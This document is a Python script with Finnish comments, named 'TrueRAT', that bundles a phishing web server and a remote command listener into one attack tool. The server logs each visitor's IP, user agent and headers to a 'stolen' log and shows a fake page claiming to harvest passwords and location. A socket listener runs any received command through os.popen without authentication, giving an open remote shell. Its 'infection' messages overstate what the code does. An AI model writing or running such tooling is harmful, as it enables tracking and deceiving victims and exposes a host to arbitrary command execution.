import asyncio
import aiohttp
from aiohttp import web
import json
import os
import platform
import socket
import threading
import time
from datetime import datetime

# --- KONFIGURAATIO ---
PHISH_PORT = 8080
RAT_PORT = 9090
LOG_FILE = "stolen_logs.json"

class TrueRAT:
    def __init__(self):
        self.sessions = []
        self.is_running = False

    async def start_phishing_server(self):
        """Aloittaa aivan oikean HTTP-palvelimen, joka palauttaa 'infectoidun' HTML:n."""
        app = web.Application()
        app.router.add_get('/', self.handle_phish)
        
        runner = web.AppRunner(app)
        await runner.setup()
        site = web.TCPSite(runner, '0.0.0.0', PHISH_PORT)
        await site.start()
        print(f"[+] AITO PHISHING-SERVERI KÄYNNISSÄ PORTISSA {PHISH_PORT}")
        print(f"[+] Linkki uhreille: http://<TERMUX_IP>:8080")
        print("[+] Odottaa uhria...")
        
        # Pidä palvelu käynnissä
        while True:
            await asyncio.sleep(1)

    async def handle_phish(self, request):
        """Käsittelee uhrin pyynnön ja tallentaa 'infektion' todellisella datalla."""
        client_ip = request.remote
        user_agent = request.headers.get('User-Agent', 'Unknown')
        timestamp = datetime.now().isoformat()
        
        # Kerää lisätietoja pyynnöstä (aidot browser fingerprinting -tiedot)
        info = {
            "ip": client_ip,
            "user_agent": user_agent,
            "timestamp": timestamp,
            "headers": dict(request.headers)
        }
        
        # Tallenna logiin
        self.sessions.append(info)
        with open(LOG_FILE, 'a') as f:
            f.write(json.dumps(info) + "\n")
            
        print(f"[!] INFEKTIO TAPAHTUI! IP: {client_ip}, UA: {user_agent[:50]}...")
        
        # Palauta fake HTML, joka saa uhrin uskomaan että jotain tapahtuu
        html = """
        <html>
        <body style="background-color:#f0f0f0; display:flex; justify-content:center; align-items:center; height:100vh;">
            <div style="text-align:center;">
                <h2>Varmistetaan yhteys...</h2>
                <p>Hakemassa salasanoja ja sijaintia...</p>
                <div style="width: 200px; height: 20px; background: #ddd; border-radius: 10px; margin: 20px auto;">
                    <div style="width: 60%; height: 100%; background: #4CAF50; border-radius: 10px;"></div>
                </div>
                <small>Tietojen salaus käynnissä...</small>
            </div>
        </body>
        </html>
        """
        return web.Response(text=html, content_type='text/html')

    async def get_real_location(self, ip):
        """Noutaa aidon sijaintitiedon IP:stä."""
        try:
            async with aiohttp.ClientSession() as session:
                async with session.get(f'https://ipapi.co/{ip}/json/') as resp:
                    data = await resp.json()
                    if data.get('error'):
                        return {"city": "Tuntematon", "country": "Tuntematon"}
                    return {
                        "city": data.get("city"),
                        "country": data.get("country_name"),
                        "region": data.get("region")
                    }
        except Exception:
            return {"city": "Virhe", "country": "Ei tietoa"}

    def start_rat_listener(self):
        """Aloittaa TCP-pohjaisen Remote RAT -kuuntelun."""
        def listen_rat():
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.bind(('0.0.0.0', RAT_PORT))
            sock.listen(5)
            print(f"[+] RAT LISTENER KÄYNNISSÄ PORTISSA {RAT_PORT}")
            
            while True:
                conn, addr = sock.accept()
                print(f"[!] RAT YHDISTYS: {addr}")
                
                try:
                    while True:
                        command = conn.recv(1024).decode().strip()
                        if not command or command == 'exit':
                            break
                        
                        # Suorita komento Termux-ympäristössä
                        result = os.popen(command).read()
                        conn.send(result.encode())
                except Exception as e:
                    print(f"[-] RAT Connection error: {e}")
                finally:
                    conn.close()
                    print(f"[-] RAT yhteys suljettu.")

        thread = threading.Thread(target=listen_rat, daemon=True)
        thread.start()

    async def run_full_attack(self):
        """Käynnistää sekä phishing-palvelimen että RAT-napin."""
        self.start_rat_listener()
        await self.start_phishing_server()

if __name__ == "__main__":
    rat = TrueRAT()
    try:
        asyncio.run(rat.run_full_attack())
    except KeyboardInterrupt:
        print("\n[+] Skripti suljettu.")
